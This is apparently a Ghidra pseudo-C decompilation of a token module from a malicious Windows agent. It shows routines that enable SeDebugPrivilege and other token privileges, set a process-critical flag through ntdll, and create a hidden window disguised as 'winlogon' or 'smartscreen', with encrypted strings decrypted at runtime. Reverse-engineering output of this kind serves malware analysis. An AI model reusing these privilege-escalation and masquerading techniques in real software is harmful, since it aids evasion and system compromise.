/*
 * agent/token.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 14   range: 0x140021640 - 0x140021e70
 *
 * decrypted strings in this module:
 *   0x140021820  "SeDebugPrivilege"
 *   0x140021870  "SeAssignPrimaryTokenPrivilege"
 *   0x1400218c0  "SeIncreaseQuotaPrivilege"
 *   0x140021b70  "winlogon"
 *   0x140021bc0  "smartscreen"
 */

/* ---- FUN_140021640 @ 0x140021640 ---- */
uint FUN_140021640(longlong param_1)

{
  code *pcVar1;
  int iVar2;
  DWORD DVar3;
  HANDLE pvVar4;
  undefined4 uVar5;
  uint local_34;
  HANDLE local_30;
  longlong local_28;
  undefined4 local_20;
  undefined8 local_1c;
  undefined4 local_14;
  undefined8 local_10;
  
  pcVar1 = DAT_1400ab2d0;
  if (param_1 == 0) {
    local_34 = 0;
  }
  else {
    local_30 = (HANDLE)0x0;
    uVar5 = 0;
    local_28 = param_1;
    pvVar4 = GetCurrentProcess();
    iVar2 = (*pcVar1)(pvVar4,0x28,&local_30);
    if (iVar2 == 0) {
      local_34 = 0;
    }
    else {
      iVar2 = (*DAT_1400ab2a8)(0,local_28,&local_10);
      if (iVar2 == 0) {
        CloseHandle(local_30);
        local_34 = 0;
      }
      else {
        local_20 = 1;
        local_1c = local_10;
        local_14 = 2;
        iVar2 = (*DAT_1400ab2b0)(local_30,0,&local_20,0x10,0,0,uVar5);
        if (iVar2 == 0) {
          local_34 = 0;
        }
        else {
          DVar3 = GetLastError();
          local_34 = (uint)(DVar3 == 0);
        }
        CloseHandle(local_30);
      }
    }
  }
  return local_34;
}

/* ---- FUN_140021760 @ 0x140021760 ---- */
void FUN_140021760(byte param_1)

{
  undefined1 local_2;
  byte local_1;
  
  local_1 = param_1 & 1;
  if (DAT_1400ab208 == (code *)0x0) {
    dynapi_ntdll();
  }
  if (DAT_1400ab208 != (code *)0x0) {
    local_2 = 0;
    (*DAT_1400ab208)((local_1 & 1) != 0,&local_2,0);
  }
  return;
}

/* ---- token_privilege_names @ 0x1400217c0 ---- */
void token_privilege_names(void)

{
  longlong lVar1;
  longlong lVar2;
  longlong lVar3;
  
  lVar1 = str_140021820() /* "SeDebugPrivilege" */;
  lVar2 = str_140021870() /* "SeAssignPrimaryTokenPrivilege" */;
  lVar3 = str_1400218c0() /* "SeIncreaseQuotaPrivilege" */;
  FUN_140021640(lVar1);
  FUN_140021640(lVar2);
  FUN_140021640(lVar3);
  FUN_140021760(1);
  return;
}

/* ---- str_140021820 @ 0x140021820 ---- */
longlong str_140021820(void)

{
  FUN_1400a59e0(0x1400a7926,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x9f0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x9f0;
}

/* ---- str_140021870 @ 0x140021870 ---- */
longlong str_140021870(void)

{
  FUN_1400a5a40(0x1400a7948,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xa20);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xa20;
}

/* ---- str_1400218c0 @ 0x1400218c0 ---- */
longlong str_1400218c0(void)

{
  FUN_1400a5aa0(0x1400a7984,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xa60);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xa60;
}

/* ---- FUN_140021910 @ 0x140021910 ---- */
undefined8 FUN_140021910(undefined8 param_1,int param_2,undefined8 param_3,undefined8 param_4)

{
  undefined8 local_20;
  
  if (param_2 == 2) {
    (*DAT_1400bb7a8)(0);
    local_20 = 0;
  }
  else if (param_2 == 0x11) {
    FUN_140021760(0);
    local_20 = 1;
  }
  else if (param_2 == 0x16) {
    local_20 = 0;
  }
  else {
    local_20 = (*DAT_1400bb7a0)(param_1,param_2,param_3,param_4);
  }
  return local_20;
}

/* ---- token_find_winlogon @ 0x1400219b0 ---- */
void token_find_winlogon(void)

{
  short sVar1;
  int iVar2;
  LPCWSTR pWVar3;
  longlong lVar4;
  undefined1 local_180 [48];
  undefined1 local_150 [8];
  code *local_148;
  HMODULE local_138;
  WCHAR *local_110;
  WCHAR local_108 [64];
  WCHAR local_88 [68];
  
  pWVar3 = (LPCWSTR)str_140021b70() /* "winlogon" */;
  FUN_140040280((undefined1 *)local_108,0,0x80);
  lstrcpynW(local_108,pWVar3,0x40);
  pWVar3 = (LPCWSTR)str_140021bc0() /* "smartscreen" */;
  FUN_140040280((undefined1 *)local_88,0,0x80);
  lstrcpynW(local_88,pWVar3,0x40);
  FUN_140040280(local_150,0,0x48);
  local_148 = FUN_140021910;
  local_138 = GetModuleHandleW((LPCWSTR)0x0);
  local_110 = local_108;
  sVar1 = (*DAT_1400bb7b0)(local_150);
  if ((sVar1 != 0) &&
     (lVar4 = (*DAT_1400bb7b8)(0,local_108,local_88,0,0x80000000,0x80000000,0x80000000,0x80000000,0,
                               0,local_138,0), lVar4 != 0)) {
    FUN_140040280(local_180,0,0x30);
    while (iVar2 = (*DAT_1400bb788)(local_180,0,0,0), iVar2 != 0) {
      (*DAT_1400bb790)(local_180);
      (*DAT_1400bb798)(local_180);
    }
  }
  return;
}

/* ---- str_140021b70 @ 0x140021b70 ---- */
longlong str_140021b70(void)

{
  FUN_1400a5b00(0x1400a79b6,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xaa0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xaa0;
}

/* ---- str_140021bc0 @ 0x140021bc0 ---- */
longlong str_140021bc0(void)

{
  FUN_1400a5800(0x1400a79c8,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xac0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xac0;
}

/* ---- FUN_140021c10 @ 0x140021c10 ---- */
undefined8 FUN_140021c10(void)

{
  user32_resolve();
  token_find_winlogon();
  return 0;
}

/* ---- FUN_140021c30 @ 0x140021c30 ---- */
bool FUN_140021c30(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  int iVar1;
  bool bVar2;
  undefined8 local_20;
  undefined8 local_18;
  undefined8 local_10;
  undefined8 local_8;
  
  local_18 = param_1;
  local_10 = param_2;
  local_8 = param_3;
  iVar1 = (*DAT_1400ab248)(param_1,param_2,&local_20);
  if (iVar1 == 0) {
    iVar1 = (*DAT_1400ab240)(local_20,local_8,0,0,0,0);
    (*DAT_1400ab298)(local_20);
    bVar2 = iVar1 == 0;
  }
  else {
    bVar2 = false;
  }
  return bVar2;
}

/* ---- FUN_140021cd0 @ 0x140021cd0 ---- */
int FUN_140021cd0(longlong param_1,char *param_2,longlong *param_3)

{
  bool bVar1;
  int iVar2;
  char *local_148;
  longlong local_140;
  int local_134;
  char *local_130;
  longlong local_118;
  longlong *local_110;
  char local_108 [264];
  
  if (((param_3 == (longlong *)0x0) || (param_2 == (char *)0x0)) || (*param_2 == '\0')) {
    local_134 = 0x57;
  }
  else {
    local_118 = 0;
    local_148 = param_2;
    local_140 = param_1;
    local_110 = param_3;
    while (*local_148 != '\0') {
      local_130 = local_108;
      while( true ) {
        bVar1 = false;
        if ((*local_148 != '\0') && (bVar1 = false, *local_148 != '\\')) {
          bVar1 = (longlong)local_130 - (longlong)local_108 < 0xff;
        }
        if (!bVar1) break;
        *local_130 = *local_148;
        local_148 = local_148 + 1;
        local_130 = local_130 + 1;
      }
      *local_130 = '\0';
      if (*local_148 == '\\') {
        local_148 = local_148 + 1;
      }
      iVar2 = (*DAT_1400ab258)(local_140,local_108,&local_118);
      if (iVar2 != 0) {
        if (local_140 != param_1) {
          (*DAT_1400ab298)(local_140);
        }
        return iVar2;
      }
      if (local_140 != param_1) {
        (*DAT_1400ab298)(local_140);
      }
      local_140 = local_118;
    }
    *local_110 = local_140;
    local_134 = 0;
  }
  return local_134;
}

/* ---- FUN_140021e70 @ 0x140021e70 ---- */
bool FUN_140021e70(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  int iVar1;
  bool bVar2;
  undefined4 local_28;
  undefined4 local_24;
  undefined8 local_20;
  undefined8 local_18;
  undefined8 local_10;
  undefined8 local_8;
  
  local_18 = param_1;
  local_10 = param_2;
  local_8 = param_3;
  iVar1 = (*DAT_1400ab248)(param_1,param_2,&local_20);
  if (iVar1 == 0) {
    local_24 = 0;
    local_28 = 0;
    iVar1 = (*DAT_1400ab240)(local_20,local_8,0,&local_24,0,&local_28);
    (*DAT_1400ab298)(local_20);
    bVar2 = iVar1 == 0;
  }
  else {
    bVar2 = false;
  }
  return bVar2;
}

